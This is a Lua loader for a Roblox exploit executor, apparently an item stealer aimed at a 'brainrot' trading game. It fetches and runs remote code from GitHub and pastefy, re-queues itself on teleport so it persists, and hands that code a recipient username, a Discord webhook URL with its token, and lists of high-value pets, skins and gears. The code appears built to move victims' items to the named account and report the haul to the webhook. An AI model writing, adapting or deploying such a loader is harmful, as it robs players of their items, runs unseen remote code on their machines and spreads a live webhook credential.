local TARGET_USER = "M6RDAD4YS"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581359728393453718/9NqnlRbJfxQwe4kGLkkb3D5gOPazXWwOOARoDn9jcRYRqTKBXJjqV9XnebYtF4RLL1HP"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Garama and Madundung"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Christmas"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Candy"] = true,
    ["Cursed"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Yin Yang"] = true,
    ["Valentines"] = true,
    ["Taco"] = true,
    ["Summer"] = true,
    ["Lucky"] = true,
    ["Lava"] = true,
    ["Halloween"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Octo"] = true,
    ["Reaper Base"] = true,
    ["Honey Bee"] = true,
    ["Bee Emperor"] = true,
    ["Tralalero"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Lava Blaster"] = true,
    ["Divine Slap"] = true,
    ["Demon's Head"] = true,
    ["Cyber Slap"] = true,
    ["Candy Sentry"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Crystal Slap"] = true,
    ["Witch's Broom"] = true,
    ["Waverider"] = true,
    ["Phantom Slap"] = true,
    ["Yin Yang Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Rainbow Slap"] = true,
    ["Yin Yang Lamp"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/LYkPHkU1/raw"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)